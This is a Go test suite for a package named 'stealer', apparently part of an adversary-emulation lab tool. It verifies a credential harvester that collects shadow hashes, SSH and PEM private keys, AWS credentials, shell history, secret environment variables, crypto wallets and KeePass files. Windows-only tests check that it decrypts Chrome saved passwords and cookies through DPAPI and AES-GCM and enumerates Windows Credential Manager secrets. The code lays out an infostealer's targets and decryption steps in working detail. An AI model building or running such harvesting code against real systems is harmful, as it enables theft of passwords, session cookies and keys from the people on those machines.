package stealer

import (
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"unicode/utf16"
)

func writeTestFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

func findingsByCategory(rep *Report) map[string][]Finding {
	out := map[string][]Finding{}
	for _, f := range rep.Findings {
		out[f.Category] = append(out[f.Category], f)
	}
	return out
}

func TestHarvestFilesAccountsEnvAndExtras(t *testing.T) {
	root := t.TempDir()
	home := filepath.Join(root, "home", "lab")
	appData := filepath.Join(root, "appdata")
	extra := filepath.Join(root, "shared")
	writeTestFile(t, filepath.Join(root, "etc", "passwd"), "root:x:0:0:root:/root:/bin/bash\nlab:x:1000:1000:Lab:/home/lab:/bin/bash\n")
	writeTestFile(t, filepath.Join(root, "etc", "shadow"), "root:$6$testsalt$hashhashhash:19000:0:99999:7:::\nlab:!:19000:0:99999:7:::\n")
	writeTestFile(t, filepath.Join(home, ".ssh", "id_ed25519"), "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END OPENSSH PRIVATE KEY-----\n")
	writeTestFile(t, filepath.Join(home, ".ssh", "id_ed25519.pub"), "ssh-ed25519 AAAA public")
	writeTestFile(t, filepath.Join(home, ".ssh", "known_hosts"), "github.com ssh-ed25519 AAAA")
	writeTestFile(t, filepath.Join(home, ".aws", "credentials"), "[default]\naws_access_key_id = AKIATEST\naws_secret_access_key = testsecret\n")
	writeTestFile(t, filepath.Join(home, ".bash_history"), "export TOKEN=abc\ngit push\n")
	writeTestFile(t, filepath.Join(appData, "Microsoft", "Windows", "PowerShell", "PSReadLine", "ConsoleHost_history.txt"), "Get-ChildItem\n")
	writeTestFile(t, filepath.Join(extra, "wallet.dat"), "wallet-bytes")
	writeTestFile(t, filepath.Join(extra, "sub", "secrets.kdbx"), "kdbx-bytes")
	writeTestFile(t, filepath.Join(extra, "sub", "notes.txt"), "not interesting")
	writeTestFile(t, filepath.Join(extra, "sub", "backup.pem"), "-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----\n")

	rep := Harvest(context.Background(), Options{
		Home: home, Root: root, AppData: appData, LocalAppData: filepath.Join(root, "no-localappdata"),
		ExtraDirs: []string{extra}, DisableBrowser: true, IncludeEnv: true,
		Env: []string{"AWS_SECRET_ACCESS_KEY=abcd1234", "PATH=/usr/bin", "DB_PASSWORD=hunter2", "EMPTY_TOKEN="},
	})
	by := findingsByCategory(rep)
	mustHave := map[string]int{
		"system_account": 2, "shadow_hash": 2, "ssh_private_key": 1, "cloud_credential": 1,
		"shell_history": 2, "environment_variable": 2, "wallet_file": 1, "vault_or_vpn": 1, "private_key_file": 1,
	}
	for cat, want := range mustHave {
		if got := len(by[cat]); got != want {
			t.Errorf("category %s: got %d findings, want %d (%+v)", cat, got, want, by[cat])
		}
	}
	// Public key, known_hosts and unrelated notes must not be collected.
	for _, f := range rep.Findings {
		if strings.HasSuffix(f.Source, "id_ed25519.pub") || strings.HasSuffix(f.Source, "known_hosts") || strings.HasSuffix(f.Source, "notes.txt") {
			t.Errorf("unexpected finding: %s", f.Source)
		}
	}
	var rootHash string
	for _, f := range by["shadow_hash"] {
		if f.Name == "root" {
			rootHash = f.Secret
		}
	}
	if rootHash != "$6$testsalt$hashhashhash" {
		t.Errorf("root hash not extracted: %q", rootHash)
	}
	var envNames []string
	for _, f := range by["environment_variable"] {
		envNames = append(envNames, f.Name)
	}
	if strings.Join(envNames, ",") != "AWS_SECRET_ACCESS_KEY,DB_PASSWORD" && strings.Join(envNames, ",") != "DB_PASSWORD,AWS_SECRET_ACCESS_KEY" {
		t.Errorf("env findings wrong: %v", envNames)
	}
}

func TestHarvestBrowserPasswords(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("DPAPI fixture is Windows-specific")
	}
	root := t.TempDir()
	localAppData := filepath.Join(root, "localappdata")
	userData := filepath.Join(localAppData, "Google", "Chrome", "User Data")
	defaultProfile := filepath.Join(userData, "Default")
	if err := os.MkdirAll(defaultProfile, 0o755); err != nil {
		t.Fatal(err)
	}
	master := make([]byte, 32)
	if _, err := rand.Read(master); err != nil {
		t.Fatal(err)
	}
	protected, err := dpapiProtect(master)
	if err != nil {
		t.Fatalf("dpapiProtect: %v", err)
	}
	localState := map[string]any{"os_crypt": map[string]any{"encrypted_key": base64.StdEncoding.EncodeToString(append([]byte("DPAPI"), protected...))}}
	lsBytes, _ := json.Marshal(localState)
	if err := os.WriteFile(filepath.Join(userData, "Local State"), lsBytes, 0o600); err != nil {
		t.Fatal(err)
	}
	encryptGCM := func(plain string) []byte {
		block, err := aes.NewCipher(master)
		if err != nil {
			t.Fatal(err)
		}
		gcm, err := cipher.NewGCM(block)
		if err != nil {
			t.Fatal(err)
		}
		nonce := make([]byte, 12)
		if _, err := rand.Read(nonce); err != nil {
			t.Fatal(err)
		}
		return append(append([]byte("v10"), nonce...), gcm.Seal(nil, nonce, []byte(plain), nil)...)
	}
	legacyDPAPI, err := dpapiProtect([]byte("legacy-dpapi-pass"))
	if err != nil {
		t.Fatal(err)
	}

	dbPath := filepath.Join(defaultProfile, "Login Data")
	db, err := sql.Open("sqlite", dbPath)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := db.Exec(`CREATE TABLE logins (origin_url TEXT, username_value TEXT, password_value BLOB)`); err != nil {
		t.Fatal(err)
	}
	rows := [][3]any{
		{"https://lab.example/login", "alice", encryptGCM("S3cret!Pass")},
		{"https://legacy.example/", "bob", append([]byte("v10"), legacyDPAPI...)},
		{"https://old.example/", "carol", legacyDPAPI},
		{"https://empty.example/", "dave", []byte{}},
	}
	for _, r := range rows {
		if _, err := db.Exec(`INSERT INTO logins(origin_url, username_value, password_value) VALUES(?,?,?)`, r[0], r[1], r[2]); err != nil {
			t.Fatal(err)
		}
	}
	if err := db.Close(); err != nil {
		t.Fatal(err)
	}

	// Chromium Cookies database: v10 GCM with host-hash prefix, legacy
	// v10+DPAPI, plaintext value, and an unsupported app-bound v20 blob.
	legacyCookie, err := dpapiProtect([]byte("legacy-cookie-value"))
	if err != nil {
		t.Fatal(err)
	}
	hostHash := sha256.Sum256([]byte("lab.example"))
	cookieDBPath := filepath.Join(defaultProfile, "Cookies")
	cdb, err := sql.Open("sqlite", cookieDBPath)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := cdb.Exec(`CREATE TABLE cookies (host_key TEXT, name TEXT, path TEXT, encrypted_value BLOB, value TEXT, is_secure INTEGER)`); err != nil {
		t.Fatal(err)
	}
	cookieRows := []struct {
		host, name, value string
		enc               []byte
		secure            int
	}{
		{"lab.example", "session", "", encryptGCM(string(hostHash[:]) + "session=abc123"), 1},
		{"legacy.example", "token", "", append([]byte("v10"), legacyCookie...), 0},
		{"plain.example", "lang", "en", []byte{}, 0},
		{"v20.example", "blocked", "", []byte("v20-app-bound-ciphertext"), 1},
	}
	for _, c := range cookieRows {
		if _, err := cdb.Exec(`INSERT INTO cookies(host_key, name, path, encrypted_value, value, is_secure) VALUES(?,?,?,?,?,?)`,
			c.host, c.name, "/", c.enc, c.value, c.secure); err != nil {
			t.Fatal(err)
		}
	}
	if err := cdb.Close(); err != nil {
		t.Fatal(err)
	}

	rep := Harvest(context.Background(), Options{Home: filepath.Join(root, "home"), Root: root, LocalAppData: localAppData, DisableBrowser: false})
	var got []Finding
	for _, f := range rep.Findings {
		if f.Category == "browser_password" {
			got = append(got, f)
		}
	}
	if len(got) != 4 {
		t.Fatalf("expected 4 browser password rows, got %d: %+v (errors=%v)", len(got), got, rep.Errors)
	}
	wantSecrets := map[string]string{"alice": "S3cret!Pass", "bob": "legacy-dpapi-pass", "carol": "legacy-dpapi-pass", "dave": ""}
	for _, f := range got {
		want, ok := wantSecrets[f.Username]
		if !ok {
			t.Errorf("unexpected username %q", f.Username)
			continue
		}
		if f.Secret != want {
			t.Errorf("user %s: got secret %q want %q (note=%q)", f.Username, f.Secret, want, f.Note)
		}
		if !strings.Contains(f.Source, "Login Data") || f.Name != "chrome/Default" || f.URL == "" {
			t.Errorf("finding metadata wrong: %+v", f)
		}
	}

	var cookies []Finding
	for _, f := range rep.Findings {
		if f.Category == "browser_cookie" {
			cookies = append(cookies, f)
		}
	}
	if len(cookies) != 4 {
		t.Fatalf("expected 4 browser cookies, got %d: %+v (errors=%v)", len(cookies), cookies, rep.Errors)
	}
	wantCookies := map[string]string{
		"session": "session=abc123", "token": "legacy-cookie-value", "lang": "en", "blocked": "",
	}
	for _, f := range cookies {
		want, ok := wantCookies[f.Username]
		if !ok {
			t.Errorf("unexpected cookie name %q", f.Username)
			continue
		}
		if f.Secret != want {
			t.Errorf("cookie %s: got %q want %q (note=%q)", f.Username, f.Secret, want, f.Note)
		}
		if f.Name != "chrome/Default" || f.URL == "" || !strings.Contains(f.Source, "Cookies") {
			t.Errorf("cookie metadata wrong: %+v", f)
		}
		if f.Username == "session" && !strings.Contains(f.Note, "secure") {
			t.Errorf("session cookie should be marked secure: %q", f.Note)
		}
		if f.Username == "blocked" && !strings.Contains(f.Note, "v20") {
			t.Errorf("v20 cookie should carry an unsupported-encryption note: %q", f.Note)
		}
	}
}

func TestWindowsCredentialManagerRoundTrip(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("Windows Credential Manager is Windows-only")
	}
	target := fmt.Sprintf("AtomicLabUnitTest/cred-%d", os.Getpid())
	u16 := utf16.Encode([]rune("lab-cred-secret-123"))
	blob := make([]byte, len(u16)*2)
	for i, v := range u16 {
		blob[2*i] = byte(v)
		blob[2*i+1] = byte(v >> 8)
	}
	if err := credWriteForTest(target, "labuser", blob); err != nil {
		t.Skipf("cannot create throwaway credential (CredWriteW): %v", err)
	}
	t.Cleanup(func() { credDeleteForTest(target) })
	found := false
	for _, f := range goCredentialManager() {
		if f.Name != target {
			continue
		}
		found = true
		if f.Category != "windows_credential" || f.Username != "labuser" || f.Secret != "lab-cred-secret-123" {
			t.Fatalf("credential finding wrong: %+v", f)
		}
		if !strings.Contains(f.Note, "type=generic") {
			t.Fatalf("credential note missing type: %q", f.Note)
		}
	}
	if !found {
		t.Fatalf("throwaway credential %q not enumerated", target)
	}
	// Deleting it must remove it from enumeration results.
	credDeleteForTest(target)
	for _, f := range goCredentialManager() {
		if f.Name == target {
			t.Fatalf("credential %q still present after delete", target)
		}
	}
}

func TestHarvestRespectsBudget(t *testing.T) {
	root := t.TempDir()
	extra := filepath.Join(root, "extra")
	for i := 0; i < 10; i++ {
		writeTestFile(t, filepath.Join(extra, fmt.Sprintf("key%d.pem", i)), strings.Repeat("K", 400))
	}
	rep := Harvest(context.Background(), Options{Home: filepath.Join(root, "nohome"), Root: root, LocalAppData: filepath.Join(root, "nolocal"), DisableBrowser: true, ExtraDirs: []string{extra}, MaxFileSize: 1000, MaxTotalBytes: 1000, MaxFiles: 100})
	if !rep.Truncated {
		t.Fatalf("expected truncated report for over-budget harvest")
	}
	total := 0
	for _, f := range rep.Findings {
		total += len(f.Data)
	}
	if total > 1000 {
		t.Fatalf("budget exceeded: %d", total)
	}
	if len(rep.Findings) == 0 {
		t.Fatalf("expected some findings before budget hit")
	}
}
